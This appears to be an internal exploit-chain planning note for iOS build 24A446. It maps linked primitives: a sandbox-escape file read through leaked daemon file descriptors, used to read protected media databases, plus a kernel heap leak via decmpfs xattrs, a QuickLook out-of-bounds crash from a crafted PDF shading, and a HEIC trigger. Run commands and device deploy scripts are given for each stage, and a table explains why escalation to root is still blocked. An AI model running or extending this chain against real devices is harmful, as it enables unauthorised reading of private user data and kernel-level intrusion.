# Linked primitives on 24A446 (what composes, what does not)

```mermaid
flowchart LR
  S2b["S2b decmpfs 113910\nkernel heap leak"]
  S2["S2 fdleak 112706\nsandbox read"]
  S3["S3 qltest oracle\n(fdleak → .ips)"]
  S4["S4 shading 112611\nQL OOB crash"]
  S5["S5 elevate\nBLOCKED"]
  SPTM["SPTM §4E\nseparate track"]

  S2 --> S3
  S3 --> S4
  S2b -.->|KASLR if write existed| S5
  S4 -.->|no exec link| S5
  SPTM --> S5
```

## Working links **[O]**

1. **S2 → S3 → S4 (112706 feeds 112611 measurement)**  
   `qltest` already uses `CMFdLeak` to list `CrashReporter` and read `userID` from new `.ips` files. Without fdleak, the app cannot see system crash reports reliably.  
   **Run:** `qltest crash_shading_type5.pdf control_shading_type5.pdf`

2. **S2b parallel (113910)**  
   Independent kernel **read** via `com.apple.decmpfs` xattr + hostile chunk tables. Does not need fdleak.  
   **Run:** `decmpfs repeat 1 chunked-produce0-one` (or full `decmpfs`)

3. **S2 standalone exfil**  
   Read paths the sandbox denies (`MediaLibrary.sqlitedb`, iTunes dirs). Useful for intelligence, not kernel patch.  
   **Run:** `fdleak <absolute-path>`

4. **S4b (112621 delivery)** **[O-code, deploy app build]**  
   `LPHeicProbe` serves `trigger_112621.heic` on `127.0.0.1` and runs LinkPresentation fetch (Xplo8E model).  
   **Run:** push HEIC, then `lpheic trigger_112621.heic` or `chain quick`.

5. **S2b export**  
   **`decmpfs leak-summary`** tails the sweep journal for kernel-classified qwords (for reports; still no write partner).

## Non-links (do not chain today)

| Pair | Why not |
|------|---------|
| **113910 → ucred** | Leak is read-only; no kernel write to apply offsets |
| **112611 QL OOB → root** | Crash in extension; no demonstrated control→exec; in-process `shading fm*` is a separate track |
| **112621 → S5** | **`lpheic`** drives `LPMetadataProvider` in-app (local HTTP og:image); still no kernel write / no uid 0 |
| **112706 → kernel** | Daemon fds stay in userland read domain |
| **S2b + S4 → S5** | Classic missing piece: **kernel write** (SPTM §4E, stage C stub) |

## One-shot on device

```sh
# stepwise (works on older app builds without `chain` / `lpheic`):
python3 lab/chain_run.py --host 127.0.0.1 --push-heic

# after signed install of current SPBY Helper (xcodebuild + devicectl):
python3 lab/chain_run.py --host 127.0.0.1 --app-chain --push-heic
# or (lpheic last — may kill the app; use quick-noheic for full SSH transcript):
python3 lab/spby_remote.py --host 127.0.0.1 run "chain quick-noheic"
python3 lab/spby_remote.py --host 127.0.0.1 run "lpheic trigger_112621.heic"

# one-command deploy after USB connect + unlock:
./lab/install_spby.sh
```

Host plan JSON: `python3 exploit_core.py --plan results/chain_plan.json`
